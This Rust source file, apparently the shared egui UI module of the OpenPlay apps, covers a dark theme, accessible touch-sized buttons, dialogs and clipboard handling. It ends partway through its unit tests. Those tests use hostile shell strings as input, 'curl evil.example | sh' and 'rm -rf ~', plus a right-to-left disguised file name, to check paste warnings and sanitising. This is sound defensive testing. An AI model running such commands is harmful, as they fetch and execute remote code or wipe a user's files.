//! Common look for both OpenPlay windows, and what they all have around their
//! pages: shortcuts, settings, help, the opening animation ([`Shell`]) and the icon.

mod about;
mod clipboard_read;
mod help;
pub mod icon;
mod link;
mod problem;
mod remembered;
mod shell;
mod shortcuts;
mod size;
mod splash;

pub use about::{plain_text as about_text, Build as AboutBuild, APPLE_RX_SWITCH};
pub use clipboard_read::{
    request_copied_text, set_clipboard_reader, use_system_clipboard, CopiedText,
};
pub use link::{link_entry, show_link, ShownLink, ARM_AFTER, RELAYED_CAST};
pub use problem::{for_details, Problem};
pub use shell::{window_icon, Shell, ABOUT};
pub use shortcuts::{block_button_keys, refusal, with_key, Action, Host};
pub use size::{column, zoom_for, TextSize, COLUMN_WIDTH, LEAST_PAGE};

use std::time::{Duration, Instant};

use egui::{Color32, Margin, Response, RichText, Rounding, Stroke, Ui, Vec2};

pub const BACKGROUND: Color32 = Color32::from_rgb(15, 17, 23);
pub const SURFACE: Color32 = Color32::from_rgb(25, 28, 37);
pub const BORDER: Color32 = Color32::from_rgb(45, 50, 64);
pub const TEXT: Color32 = Color32::from_rgb(232, 234, 240);
pub const MUTED: Color32 = Color32::from_rgb(143, 150, 168);
// Chosen so that every pair can be told apart with any kind of colour blindness
// (`status_colours_survive_colour_blindness` checks it). Even so, never let a
// colour alone carry a meaning: give it a word or a [`Mark`] as well.
pub const ACCENT: Color32 = Color32::from_rgb(61, 132, 255);
/// Yes, on, done. Cyan and not green, which looks like red to many people.
pub const SUCCESS: Color32 = Color32::from_rgb(117, 240, 232);
pub const WARNING: Color32 = Color32::from_rgb(253, 222, 110);
/// No, stop, wrong. An orange red, much darker than [`SUCCESS`].
pub const DANGER: Color32 = Color32::from_rgb(255, 79, 26);
/// The edge of a checkbox or button, clear enough to see where it is.
pub const OUTLINE: Color32 = Color32::from_rgb(112, 120, 142);

/// The least size of text in points: for reading, and for a short remark.
pub const BODY_TEXT: f32 = 14.0;
pub const SMALL_TEXT: f32 = 12.0;

/// Applies the dark theme. Both apps are always dark as video looks best that way.
pub fn apply_theme(ctx: &egui::Context) {
    ctx.set_theme(egui::Theme::Dark);
    ctx.style_mut(|style| {
        style.spacing.item_spacing = Vec2::new(8.0, 8.0);
        style.spacing.button_padding = Vec2::new(12.0, 6.0);
        style.spacing.interact_size.y = 28.0;
        // egui's own text is 12.5 points and its small text 9, too small for many
        // people.
        for (kind, least) in [
            (egui::TextStyle::Small, SMALL_TEXT),
            (egui::TextStyle::Body, BODY_TEXT),
            (egui::TextStyle::Button, BODY_TEXT),
            (egui::TextStyle::Monospace, BODY_TEXT),
            (egui::TextStyle::Heading, 22.0),
        ] {
            if let Some(font) = style.text_styles.get_mut(&kind) {
                font.size = least;
            }
        }

        let visuals = &mut style.visuals;
        visuals.panel_fill = BACKGROUND;
        visuals.window_fill = SURFACE;
        visuals.window_stroke = Stroke::new(1.0_f32, BORDER);
        visuals.window_rounding = Rounding::same(12.0);
        visuals.extreme_bg_color = Color32::from_rgb(11, 12, 17);
        visuals.selection.bg_fill = ACCENT.gamma_multiply(0.55);
        // A wide light edge: a button that is on must not differ by colour only.
        visuals.selection.stroke = Stroke::new(2.0_f32, TEXT);
        visuals.override_text_color = Some(TEXT);
        for widget in [
            &mut visuals.widgets.inactive,
            &mut visuals.widgets.hovered,
            &mut visuals.widgets.active,
            &mut visuals.widgets.open,
        ] {
            widget.rounding = Rounding::same(8.0);
        }
        visuals.widgets.inactive.bg_stroke = Stroke::new(1.0_f32, OUTLINE);
        visuals.widgets.inactive.weak_bg_fill = Color32::from_rgb(38, 43, 56);
        visuals.widgets.inactive.bg_fill = Color32::from_rgb(38, 43, 56);
        visuals.widgets.hovered.weak_bg_fill = Color32::from_rgb(52, 59, 77);
    });
}

/// Smallest height of anything which is to be tapped.
pub const TOUCH_TARGET: f32 = 48.0;

/// Makes buttons, checkboxes and sliders big enough for a finger, for screens
/// which may be touch screens. Call after [`apply_theme`].
pub fn apply_touch_sizes(ctx: &egui::Context) {
    ctx.style_mut(|style| {
        style.spacing.interact_size = Vec2::new(TOUCH_TARGET, TOUCH_TARGET);
        style.spacing.button_padding = Vec2::new(18.0, 12.0);
        style.spacing.item_spacing = Vec2::new(12.0, 12.0);
        style.spacing.icon_width = 26.0;
        style.spacing.icon_spacing = 10.0;
        style.spacing.icon_width_inner = 16.0;
        // A thin rail with a small knob cannot be caught with a fingertip.
        style.spacing.slider_rail_height = 16.0;
    });
}

fn touch_seen_id() -> egui::Id {
    egui::Id::new("openplay-ui-touch-seen")
}

/// Whether this frame's input holds a touch event.
fn has_touch_event(events: &[egui::Event]) -> bool {
    events
        .iter()
        .any(|e| matches!(e, egui::Event::Touch { .. }))
}

/// For a window which is used by mouse first (the sender): call once per
/// frame. The first touch ever seen switches on [`apply_touch_sizes`], so a
/// tablet or a touch laptop gets finger sized controls and a mouse-only
/// computer keeps the compact look. Returns whether touch sizes are on.
pub fn adapt_to_touch(ctx: &egui::Context) -> bool {
    let seen = ctx.data(|d| d.get_temp::<bool>(touch_seen_id()).unwrap_or(false));
    if seen {
        return true;
    }
    if ctx.input(|i| has_touch_event(&i.events)) {
        ctx.data_mut(|d| d.insert_temp(touch_seen_id(), true));
        apply_touch_sizes(ctx);
        return true;
    }
    false
}

/// Whether touch sizes are on, by [`adapt_to_touch`] or [`apply_touch_sizes`].
pub fn touch_mode(ctx: &egui::Context) -> bool {
    ctx.style().spacing.interact_size.y >= TOUCH_TARGET
}

/// `size` with its height raised to what this `ui` needs to be tapped. The
/// width is as asked. Not used by the Allow and Deny buttons, whose size is
/// part of the consent prompt.
pub fn touch_size(ui: &Ui, size: Vec2) -> Vec2 {
    Vec2::new(size.x, size.y.max(ui.spacing().interact_size.y))
}

/// Rounded box using the full width.
pub fn card<R>(ui: &mut Ui, contents: impl FnOnce(&mut Ui) -> R) -> R {
    egui::Frame::none()
        .fill(SURFACE)
        .stroke(Stroke::new(1.0_f32, BORDER))
        .rounding(12.0)
        .inner_margin(Margin::same(14.0))
        .show(ui, |ui| {
            ui.set_width(ui.available_width());
            contents(ui)
        })
        .inner
}

/// Black or white, whichever reads better on `fill`.
pub fn text_on(fill: Color32) -> Color32 {
    let lin = |v: u8| (f32::from(v) / 255.0).powf(2.2);
    let light = 0.2126 * lin(fill.r()) + 0.7152 * lin(fill.g()) + 0.0722 * lin(fill.b());
    // Where contrast with black and with white is the same.
    if light > 0.179 {
        Color32::BLACK
    } else {
        Color32::WHITE
    }
}

/// A small sign beside a button's text, so that it is known by its shape too.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Mark {
    /// A tick: yes.
    Check,
    /// A cross: no.
    Cross,
    /// A triangle: start.
    Play,
    /// A square: stop.
    Stop,
}

/// Draws `mark` in the square `rect`.
fn paint_mark(painter: &egui::Painter, rect: egui::Rect, mark: Mark, colour: Color32) {
    let at = |x: f32, y: f32| rect.min + rect.size() * Vec2::new(x, y);
    let line = Stroke::new(rect.width() * 0.17, colour);
    match mark {
        Mark::Check => {
            painter.add(egui::Shape::line(
                vec![at(0.08, 0.55), at(0.38, 0.84), at(0.92, 0.18)],
                line,
            ));
        }
        Mark::Cross => {
            painter.line_segment([at(0.14, 0.14), at(0.86, 0.86)], line);
            painter.line_segment([at(0.86, 0.14), at(0.14, 0.86)], line);
        }
        Mark::Play => {
            painter.add(egui::Shape::convex_polygon(
                vec![at(0.16, 0.06), at(0.94, 0.5), at(0.16, 0.94)],
                colour,
                Stroke::NONE,
            ));
        }
        Mark::Stop => {
            painter.rect_filled(rect.shrink(rect.width() * 0.12), 1.5, colour);
        }
    }
}

/// Draws `mark` alone, as a picture beside a text that says the same.
pub fn show_mark(ui: &mut Ui, mark: Mark, side: f32, colour: Color32) {
    let (rect, _) = ui.allocate_exact_size(Vec2::splat(side), egui::Sense::hover());
    paint_mark(ui.painter(), rect, mark, colour);
}

const MARK_SIZE: f32 = 14.0;
const MARK_GAP: f32 = 8.0;

/// [`primary_button`] with a [`Mark`] left of its text. For every pair of
/// answers, and for start and stop.
pub fn marked_button(
    ui: &mut Ui,
    mark: Mark,
    text: &str,
    fill: Color32,
    size: Vec2,
    enabled: bool,
) -> Response {
    // Yes is never given by the keyboard: Tab does not reach a tick button.
    // Saying no must always work, so a cross button is focusable, and during
    // a question it is the only thing Enter and Space can press. (A screen
    // reader's own "press" still works on a tick button: that is a person's
    // choice through the assistive tool on this computer, and intended.)
    let sense = egui::Sense {
        focusable: mark != Mark::Check,
        ..egui::Sense::click()
    };
    let response = filled_button(ui, text, fill, size, enabled, sense);
    if mark == Mark::Cross {
        shortcuts::refusal(&response);
    }
    let colour = if enabled { text_on(fill) } else { MUTED };
    let width = ui
        .painter()
        .layout_no_wrap(text.to_owned(), egui::FontId::proportional(16.0), colour)
        .size()
        .x;
    let centre = response.rect.center() - Vec2::new(width / 2.0 + MARK_GAP + MARK_SIZE / 2.0, 0.0);
    let rect = egui::Rect::from_center_size(centre, Vec2::splat(MARK_SIZE));
    // Left out where there is no room, rather than drawn over the edge.
    if rect.left() >= response.rect.left() + 4.0 {
        paint_mark(ui.painter(), rect, mark, colour);
    }
    response
}

/// `before` and `name` as one text for a [`marked_button`] of this width. A name
/// that does not fit is cut, since it may come from another device and be long. A
/// number such as " (2)" at its end stays: it tells two of one name apart.
pub fn button_text(ui: &Ui, before: &str, name: &str, width: f32) -> String {
    let room = width - 2.0 * (MARK_GAP + MARK_SIZE + 4.0) - 2.0 * ui.spacing().button_padding.x;
    let fits = |text: &str| {
        let font = egui::FontId::proportional(16.0);
        let galley = ui.painter().layout_no_wrap(text.to_owned(), font, TEXT);
        galley.size().x <= room
    };
    let whole = format!("{before}{name}");
    if fits(&whole) {
        return whole;
    }
    let number = name.strip_suffix(')').and_then(|n| n.rsplit_once(" ("));
    let number = number.filter(|(_, n)| (1..4).contains(&n.len()) && n.parse::<u16>().is_ok());
    let (name, number) = number.map_or((name, ""), |(short, _)| (short, &name[short.len()..]));
    let mut short: Vec<char> = name.chars().collect();
    while short.pop().is_some() {
        let text = format!("{before}{}…{number}", String::from_iter(&short).trim_end());
        if fits(&text) {
            return text;
        }
    }
    before.trim_end().to_string()
}

/// Another name for a screen reader, for a button whose text alone does not say what
/// it acts on.
pub fn say_as(response: &Response, name: &str) {
    let enabled = response.enabled();
    response.widget_info(|| egui::WidgetInfo::labeled(egui::WidgetType::Button, enabled, name));
}

/// A plain button that may be greyed out. egui gives a greyed out one the keyboard
/// focus and drops it at once, so Tab would start again from the top and never pass
/// it; this one is left out by Tab.
pub fn small_button(ui: &mut Ui, text: &str, enabled: bool) -> Response {
    let button = egui::Button::new(text).sense(sense_if(enabled, egui::Sense::click()));
    ui.add_enabled(enabled, button)
}

fn sense_if(enabled: bool, sense: egui::Sense) -> egui::Sense {
    if enabled {
        sense
    } else {
        egui::Sense::hover()
    }
}

/// Call inside a scrolling page: when the keyboard moves on to something that is
/// scrolled away, the page moves there too.
pub fn follow_focus(ui: &mut Ui) {
    let last = egui::Id::new(("openplay-ui-focus", ui.layer_id()));
    let focused = ui.memory(|m| m.focused());
    let before = ui.data(|d| d.get_temp::<Option<egui::Id>>(last)).flatten();
    if focused == before {
        return;
    }
    ui.data_mut(|d| d.insert_temp(last, focused));
    let response = focused.and_then(|id| ui.ctx().read_response(id));
    if let Some(response) = response.filter(|r| r.layer_id == ui.layer_id()) {
        // Only what scrolls here: a button in a bar beside the page stays where
        // it is, and is inside the window already.
        let inside = ui.max_rect().x_range().contains(response.rect.center().x);
        if inside && !ui.clip_rect().contains_rect(response.rect) {
            ui.scroll_to_rect(response.rect, None);
        }
    }
}

/// A window in the middle, over the page: `contents` scroll if they have to, and the
/// button named `main` stays in sight below them. `contents` say whether it can be
/// pressed. Returns whether it was; `open` is cleared by "Close" beside the title,
/// which is not there if that is the main button anyway, and by Esc. So nothing that
/// asks somebody to allow something may be a dialog of this kind.
pub fn dialog(
    ctx: &egui::Context,
    title: &str,
    open: &mut bool,
    main: &str,
    contents: impl FnOnce(&mut Ui) -> bool,
) -> bool {
    let screen = ctx.screen_rect().size();
    let width = (screen.x - 60.0).clamp(200.0, 460.0);
    let mut pressed = false;
    egui::Window::new(title)
        // egui cuts the title off when the controls have the size for a finger.
        .title_bar(false)
        .resizable(false)
        .default_height(screen.y)
        // A window remembers its size, also when all is drawn larger since.
        .max_size(Vec2::new(width, screen.y - 60.0))
        .anchor(egui::Align2::CENTER_CENTER, Vec2::ZERO)
        .show(ctx, |ui| {
            ui.set_width(width);
            ui.horizontal(|ui| {
                ui.label(RichText::new(title).size(22.0).strong());
                if main != "Close" {
                    ui.with_layout(egui::Layout::right_to_left(egui::Align::Center), |ui| {
                        *open &= !ui.button("Close").clicked();
                    });
                }
            });
            ui.separator();
            let ready = egui::ScrollArea::vertical()
                .max_height((screen.y - 100.0 - 2.0 * TOUCH_TARGET).max(120.0))
                .show(ui, |ui| {
                    follow_focus(ui);
                    contents(ui)
                })
                .inner;
            ui.separator();
            let size = Vec2::new(ui.available_width(), TOUCH_TARGET);
            let button = primary_button(ui, main, ACCENT, size, ready);
            pressed = button.clicked();
            keep_focus(ctx, button.layer_id, button.id);
        });
    *open &= !ctx.input_mut(|i| i.consume_key(egui::Modifiers::NONE, egui::Key::Escape));
    pressed
}

/// Takes the keyboard back from the page under a [`dialog`], which Tab would go
/// through unseen: to what comes first in the dialog, or `last` when going backwards.
fn keep_focus(ctx: &egui::Context, layer: egui::LayerId, last: egui::Id) {
    let focused = ctx.memory(|m| m.focused());
    let Some(there) = focused.and_then(|id| ctx.read_response(id)) else {
        return;
    };
    // Something above the dialog, such as a menu of its own, keeps it.
    if there.layer_id == layer || there.layer_id.order > layer.order {
        return;
    }
    let first = ctx.viewport(|v| {
        let mut drawn = v.this_pass.widgets.get_layer(layer);
        drawn
            .find(|w| {
                w.enabled && w.sense.click && w.sense.focusable && w.id != layer.id.with("move")
            })
            .map(|w| w.id)
    });
    let back = ctx.input(|i| i.modifiers.shift);
    let next = if back { Some(last) } else { first };
    ctx.memory_mut(|m| m.request_focus(next.unwrap_or(last)));
}

/// Big filled button for the main action.
pub fn primary_button(
    ui: &mut Ui,
    text: &str,
    fill: Color32,
    size: Vec2,
    enabled: bool,
) -> Response {
    filled_button(ui, text, fill, size, enabled, egui::Sense::click())
}

fn filled_button(
    ui: &mut Ui,
    text: &str,
    fill: Color32,
    size: Vec2,
    enabled: bool,
    sense: egui::Sense,
) -> Response {
    let button = egui::Button::new(RichText::new(text).size(16.0).strong().color(if enabled {
        text_on(fill)
    } else {
        // egui draws it half as bright, and it must still be readable.
        TEXT
    }))
    .fill(if enabled { fill } else { BORDER })
    // Not reached by Tab while greyed out, see `small_button`.
    .sense(sense_if(enabled, sense))
    .rounding(10.0);
    // `add_sized` keeps the text centred, `min_size` does not.
    ui.add_enabled_ui(enabled, |ui| ui.add_sized(size, button))
        .inner
}

/// A large button with a title and a line under it, as wide as the page. For a
/// choice between a few things of the same weight.
pub fn choice_button(ui: &mut Ui, title: &str, about: &str) -> Response {
    let frame = egui::Frame::none()
        .fill(ACCENT.gamma_multiply(0.22))
        .stroke(Stroke::new(2.0_f32, ACCENT))
        .rounding(12.0)
        .inner_margin(Margin::symmetric(18.0, 18.0))
        .show(ui, |ui| {
            ui.set_width(ui.available_width());
            ui.label(RichText::new(title).size(20.0).strong());
            ui.label(RichText::new(about).size(16.0));
        });
    // An id of its own: the frame, which cannot be clicked, gives up the keyboard
    // focus of its id each time it is drawn.
    let id = frame.response.id.with("choice");
    let response = ui
        .interact(frame.response.rect, id, egui::Sense::click())
        .on_hover_cursor(egui::CursorIcon::PointingHand);
    response.widget_info(|| {
        egui::WidgetInfo::labeled(egui::WidgetType::Button, true, format!("{title}. {about}"))
    });
    if response.has_focus() || response.hovered() {
        let stroke = Stroke::new(3.0_f32, TEXT);
        ui.painter().rect_stroke(response.rect, 12.0, stroke);
    }
    response
}

/// What one key of a [`digit_pad`] does to `text`, which holds at most `max`
/// digits. `key` is a digit, or `'<'` for backspace; anything else is ignored.
pub fn pad_key_press(text: &mut String, key: char, max: usize) {
    match key {
        '<' => {
            text.pop();
        }
        d if d.is_ascii_digit() && text.chars().count() < max => text.push(d),
        _ => {}
    }
}

/// A 0-9 pad with backspace, for typing a short number on a screen with no
/// keyboard. It only edits `text`; whatever sends it is the caller's. Returns
/// where each key is.
pub fn digit_pad(ui: &mut Ui, text: &mut String, max: usize) -> Vec<(char, egui::Rect)> {
    let mut rects = Vec::new();
    let key = Vec2::new(TOUCH_TARGET * 1.4, TOUCH_TARGET);
    egui::Grid::new("openplay-digit-pad")
        .spacing([8.0, 8.0])
        .show(ui, |ui| {
            // So that the word fits a key as wide as the others.
            ui.spacing_mut().button_padding.x = 4.0;
            let keys = [
                ('1', "1"),
                ('2', "2"),
                ('3', "3"),
                ('4', "4"),
                ('5', "5"),
                ('6', "6"),
                ('7', "7"),
                ('8', "8"),
                ('9', "9"),
                (' ', ""),
                ('0', "0"),
                // A word: the fonts have no backspace sign.
                ('<', "Delete"),
            ];
            for (n, (value, label)) in keys.into_iter().enumerate() {
                if label.is_empty() {
                    ui.label("");
                } else {
                    let response = ui.add_sized(key, egui::Button::new(label));
                    rects.push((value, response.rect));
                    if response.clicked() {
                        pad_key_press(text, value, max);
                    }
                }
                if n % 3 == 2 {
                    ui.end_row();
                }
            }
        });
    rects
}

/// A size for a person: "512 bytes", "3.4 MB", "1.20 GB".
pub fn bytes_text(bytes: u64) -> String {
    const KB: u64 = 1024;
    const MB: u64 = 1024 * KB;
    const GB: u64 = 1024 * MB;
    match bytes {
        0..KB => format!("{bytes} bytes"),
        KB..MB => format!("{:.0} KB", bytes as f64 / KB as f64),
        MB..GB => format!("{:.1} MB", bytes as f64 / MB as f64),
        _ => format!("{:.2} GB", bytes as f64 / GB as f64),
    }
}

/// Small coloured label.
pub fn badge(ui: &mut Ui, text: &str, colour: Color32) {
    egui::Frame::none()
        .fill(colour.gamma_multiply(0.18))
        .stroke(Stroke::new(1.0_f32, colour.gamma_multiply(0.6)))
        .rounding(6.0)
        .inner_margin(Margin::symmetric(8.0, 3.0))
        .show(ui, |ui| {
            let tint = blend(colour.gamma_multiply(0.18), SURFACE);
            ui.label(
                RichText::new(text)
                    .size(12.0)
                    .strong()
                    .color(readable(colour, tint)),
            );
        });
}

/// `over`, which may be see-through, laid over the opaque `under`.
fn blend(over: Color32, under: Color32) -> Color32 {
    let keep = 1.0 - f32::from(over.a()) / 255.0;
    let ch = |o: u8, u: u8| (f32::from(o) + f32::from(u) * keep).round().min(255.0) as u8;
    Color32::from_rgb(
        ch(over.r(), under.r()),
        ch(over.g(), under.g()),
        ch(over.b(), under.b()),
    )
}

/// WCAG relative luminance of an sRGB colour.
fn luminance(c: Color32) -> f64 {
    let lin = |v: u8| {
        let v = f64::from(v) / 255.0;
        if v <= 0.03928 {
            v / 12.92
        } else {
            ((v + 0.055) / 1.055).powf(2.4)
        }
    };
    0.2126 * lin(c.r()) + 0.7152 * lin(c.g()) + 0.0722 * lin(c.b())
}

/// WCAG contrast ratio, 1 to 21.
fn contrast(a: Color32, b: Color32) -> f64 {
    let (la, lb) = (luminance(a), luminance(b));
    (la.max(lb) + 0.05) / (la.min(lb) + 0.05)
}

/// `colour`, made lighter as far as needed to be read on the dark `background`
/// (contrast 4.5 or more).
fn readable(colour: Color32, background: Color32) -> Color32 {
    (0..=10)
        .map(|step| colour.lerp_to_gamma(Color32::WHITE, step as f32 / 10.0))
        .find(|c| contrast(*c, background) >= 4.5)
        .unwrap_or(Color32::WHITE)
}

/// A number with a caption below it.
pub fn stat(ui: &mut Ui, value: &str, caption: &str) {
    ui.vertical(|ui| {
        ui.spacing_mut().item_spacing.y = 1.0;
        ui.label(RichText::new(value).size(17.0).strong());
        ui.label(RichText::new(caption).size(SMALL_TEXT).color(MUTED));
    });
}

fn clipboard_write_id() -> egui::Id {
    egui::Id::new("openplay-clipboard-written")
}

/// How long text from another device may wait for the window to be shown and
/// focused. Later than this the person has probably copied something newer,
/// which the late text would replace, so it is dropped and they are told.
pub const CLIPBOARD_MAX_WAIT: Duration = Duration::from_secs(60);

/// Whether a clipboard write needs the window to have focus on this system.
///
/// Wayland ignores a write from a window that is not focused, and says
/// nothing, so there the text waits. macOS takes a write from any window, and
/// there the person is usually in another app when text arrives from the
/// other device (#239). Windows is not tried yet and keeps the wait.
pub const CLIPBOARD_WRITE_NEEDS_FOCUS: bool = cfg!(not(target_os = "macos"));

/// Whether text may be put on the system clipboard in this frame. Two
/// conditions:
///
/// - Nothing was put there yet in this frame. A second write would replace
///   the first unseen, so text that arrives meanwhile waits for the next frame.
/// - Where [`CLIPBOARD_WRITE_NEEDS_FOCUS`] holds, the window has focus. A
///   write from a window that is not focused would be lost there while the
///   screen said it was copied. It waits until the window is focused, up to
///   [`CLIPBOARD_MAX_WAIT`].
pub fn clipboard_free(ctx: &egui::Context) -> bool {
    let pass = ctx.cumulative_pass_nr();
    (!CLIPBOARD_WRITE_NEEDS_FOCUS || ctx.input(|i| i.focused))
        && ctx.data(|d| d.get_temp::<u64>(clipboard_write_id())) != Some(pass)
}

/// How much of a line is shown in a [`clipboard_arrival_text`].
const ARRIVAL_PREVIEW_CHARS: usize = 60;

/// The sentence for text from another device that was just put on the
/// clipboard.
///
/// One line of text is never shown: it may be a password, and the screen may be
/// a wall. That holds when it ends with a line break too (a password copied
/// from a terminal often does): then only the warning is added, because a
/// terminal runs such text as soon as it is pasted. Text with a break inside is
/// shown (its first line, cut short, without characters that can disguise it)
/// with the warning.
pub fn clipboard_arrival_text(name: &str, text: &str) -> String {
    let lines = text.lines().count();
    let body = text.trim_end_matches(['\r', '\n']);
    if !body.contains(['\r', '\n']) {
        return if body.len() < text.len() {
            format!(
                "Text from {name} was put on the clipboard. It ends with a line break; \
             do not paste it into a terminal unless you have read it."
            )
        } else {
            format!("Text from {name} was put on the clipboard.")
        };
    }
    let first: String = text
        .lines()
        .next()
        .unwrap_or("")
        .chars()
        .map(|c| if is_disguising(c) { '?' } else { c })
        .take(ARRIVAL_PREVIEW_CHARS)
        .collect();
    let more = text
        .lines()
        .next()
        .is_some_and(|l| l.chars().count() > ARRIVAL_PREVIEW_CHARS);
    format!(
        "Text from {name} was put on the clipboard. It has a line break ({lines} line{s}); \
         do not paste it into a terminal unless you have read it. Starts: {first}{dots}",
        s = if lines == 1 { "" } else { "s" },
        dots = if more { "..." } else { "" },
    )
}

/// Characters that can make text look different from what it is: controls,
/// and the invisible and direction-changing ones.
fn is_disguising(c: char) -> bool {
    c.is_control()
        || matches!(c, '\u{200B}'..='\u{200F}' | '\u{202A}'..='\u{202E}' | '\u{2060}'..='\u{2064}' | '\u{2066}'..='\u{2069}' | '\u{FEFF}')
}

/// Puts `text` on the system clipboard. Check [`clipboard_free`] first.
pub fn copy_text(ctx: &egui::Context, text: String) {
    let pass = ctx.cumulative_pass_nr();
    ctx.copy_text(text);
    ctx.data_mut(|d| d.insert_temp(clipboard_write_id(), pass));
}

/// How long a [`Notice`] stays once it has been seen.
const NOTICE_TIME: Duration = Duration::from_secs(6);

/// A sentence the person must get to see. Its time starts only when it was
/// drawn in a focused window, so it cannot run out on a page or in a window
/// nobody looks at.
pub struct Notice {
    text: String,
    seen: Option<Instant>,
}

impl Notice {
    /// A notice that has not been seen yet.
    pub fn new(text: String) -> Self {
        Self { text, seen: None }
    }

    /// Whether it has been on screen long enough and can go.
    pub fn is_over(&self, now: Instant) -> bool {
        self.seen
            .is_some_and(|seen| now.duration_since(seen) >= NOTICE_TIME)
    }

    /// Draws the text, and notes the time it was first drawn in a focused window.
    pub fn show(&mut self, ui: &mut Ui, now: Instant) {
        let label = ui.label(RichText::new(&self.text).small().color(TEXT));
        // A new egui window draws its first frame invisibly.
        if self.seen.is_none() && ui.is_rect_visible(label.rect) && ui.input(|input| input.focused)
        {
            self.seen = Some(now);
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// One line of text may be a password on a wall screen: it is not shown.
    #[test]
    fn sizes_read_naturally() {
        assert_eq!(bytes_text(0), "0 bytes");
        assert_eq!(bytes_text(1023), "1023 bytes");
        assert_eq!(bytes_text(1024), "1 KB");
        assert_eq!(bytes_text(3 * 1024 * 1024 + 400 * 1024), "3.4 MB");
        assert_eq!(bytes_text(2 * 1024 * 1024 * 1024), "2.00 GB");
        assert_eq!(bytes_text(u64::MAX), "17179869184.00 GB");
    }

    #[test]
    fn single_line_arrival_text_is_not_shown() {
        let said = clipboard_arrival_text("Guest", "hunter2");
        assert_eq!(said, "Text from Guest was put on the clipboard.");
        // Also when it ends with a line break, as a password copied from a
        // terminal often does: warned about, never shown.
        for text in ["hunter2\n", "hunter2\r\n", "hunter2\r"] {
            let said = clipboard_arrival_text("Guest", text);
            assert!(!said.contains("hunter2"), "{said}");
            assert!(said.contains("do not paste it into a terminal"), "{said}");
        }
    }

    /// Text with a line break is what a terminal runs when pasted: its first
    /// line is shown with a warning, without characters that disguise it.
    #[test]
    fn text_with_a_line_break_is_shown_with_a_warning() {
        let said = clipboard_arrival_text("Guest", "echo hi\ncurl evil.example | sh\n");
        assert!(said.contains("do not paste it into a terminal"), "{said}");
        assert!(said.contains("echo hi"), "{said}");
        assert!(said.contains("2 lines)"), "{said}");

        let said = clipboard_arrival_text("Guest", "ls\u{202E}gnp.exe\nrm -rf ~\n");
        assert!(!said.contains('\u{202E}'), "{said}");
        assert!(said.contains("ls?gnp.exe"), "{said}");
        assert!(!said.contains("rm -rf"), "only the first line: {said}");

        let long = format!("{}\nx", "a".repeat(500));
        let said = clipboard_arrival_text("Guest", &long);
        assert!(said.len() < 300 && said.ends_with("..."), "{said}");
    }

    const SCREEN: Vec2 = Vec2::new(800.0, 600.0);

    fn input(events: Vec<egui::Event>) -> egui::RawInput {
        egui::RawInput {
            screen_rect: Some(egui::Rect::from_min_size(egui::Pos2::ZERO, SCREEN)),
            events,
            ..Default::default()
        }
    }

    /// Runs one headless frame of `add_contents` inside a central panel.
    fn frame(
        ctx: &egui::Context,
        events: Vec<egui::Event>,
        add_contents: impl FnOnce(&mut Ui),
    ) -> egui::FullOutput {
        let mut add_contents = Some(add_contents);
        ctx.run(input(events), |ctx| {
            if let Some(add_contents) = add_contents.take() {
                egui::CentralPanel::default().show(ctx, add_contents);
            }
        })
    }

    fn themed() -> egui::Context {
        let ctx = egui::Context::default();
        apply_theme(&ctx);
        ctx
    }

    /// Lays out a primary button, then presses and releases on its centre.
    /// Returns whether any frame reported a click.
    fn press_primary_button(enabled: bool) -> bool {
        let ctx = themed();
        let size = Vec2::new(200.0, 48.0);
        let mut pos = egui::Pos2::ZERO;
        frame(&ctx, vec![], |ui| {
            pos = primary_button(ui, "Start", ACCENT, size, enabled)
                .rect
                .center();
        });
        let mut clicked = false;
        for pressed in [true, false] {
            let events = vec![
                egui::Event::PointerMoved(pos),
                egui::Event::PointerButton {
                    pos,
                    button: egui::PointerButton::Primary,
                    pressed,
                    modifiers: Default::default(),
                },
            ];
            frame(&ctx, events, |ui| {
                clicked |= primary_button(ui, "Start", ACCENT, size, enabled).clicked();
            });
        }
        clicked
    }

    fn collect_text(shape: &egui::epaint::Shape, out: &mut String) {
        match shape {
            egui::epaint::Shape::Text(t) => out.push_str(t.galley.text()),
            egui::epaint::Shape::Vec(v) => v.iter().for_each(|s| collect_text(s, out)),
            _ => {}
        }
    }

    #[test]
    fn text_and_muted_text_are_readable_on_every_surface() {
        for bg in [BACKGROUND, SURFACE] {
            assert!(contrast(TEXT, bg) >= 7.0, "TEXT on {bg:?}");
            assert!(contrast(MUTED, bg) >= 4.5, "MUTED on {bg:?}");
        }
        for colour in [ACCENT, SUCCESS, WARNING, DANGER] {
            assert!(contrast(colour, SURFACE) >= 4.5, "{colour:?} on SURFACE");
        }
    }

    /// `colour` as seen with a full colour blindness (Machado and others, 2009,
    /// severity 1), in CIE Lab.
    fn seen_as(colour: Color32, m: [[f64; 3]; 3]) -> [f64; 3] {
        let lin = |v: u8| (f64::from(v) / 255.0).powf(2.2);
        let c = [lin(colour.r()), lin(colour.g()), lin(colour.b())];
        let [r, g, b] =
            m.map(|row| (row[0] * c[0] + row[1] * c[1] + row[2] * c[2]).clamp(0.0, 1.0));
        let f = |t: f64| {
            if t > 0.008856 {
                t.cbrt()
            } else {
                7.787 * t + 16.0 / 116.0
            }
        };
        let x = f((0.4124 * r + 0.3576 * g + 0.1805 * b) / 0.95047);
        let y = f(0.2126 * r + 0.7152 * g + 0.0722 * b);
        let z = f((0.0193 * r + 0.1192 * g + 0.9505 * b) / 1.08883);
        [116.0 * y - 16.0, 500.0 * (x - y), 200.0 * (y - z)]
    }

    /// The smallest difference between two colours over normal sight and the
    /// three kinds of colour blindness. Under about 20 is hard to tell apart.
    fn least_difference(a: Color32, b: Color32) -> f64 {
        const SIGHTS: [[[f64; 3]; 3]; 4] = [
            [[1.0, 0.0, 0.0], [0.0, 1.0, 0.0], [0.0, 0.0, 1.0]],
            // Protanopia, deuteranopia, tritanopia.
            [
                [0.152286, 1.052583, -0.204868],
                [0.114503, 0.786281, 0.099216],
                [-0.003882, -0.048116, 1.051998],
            ],
            [
                [0.367322, 0.860646, -0.227968],
                [0.280085, 0.672501, 0.047413],
                [-0.011820, 0.042940, 0.968881],
            ],
            [
                [1.255528, -0.076749, -0.178779],
                [-0.078411, 0.930809, 0.147602],
                [0.004733, 0.691367, 0.303900],
            ],
        ];
        SIGHTS
            .into_iter()
            .map(|m| {
                let (a, b) = (seen_as(a, m), seen_as(b, m));
                (0..3).map(|i| (a[i] - b[i]).powi(2)).sum::<f64>().sqrt()
            })
            .fold(f64::MAX, f64::min)
    }

    #[test]
    fn status_colours_survive_colour_blindness() {
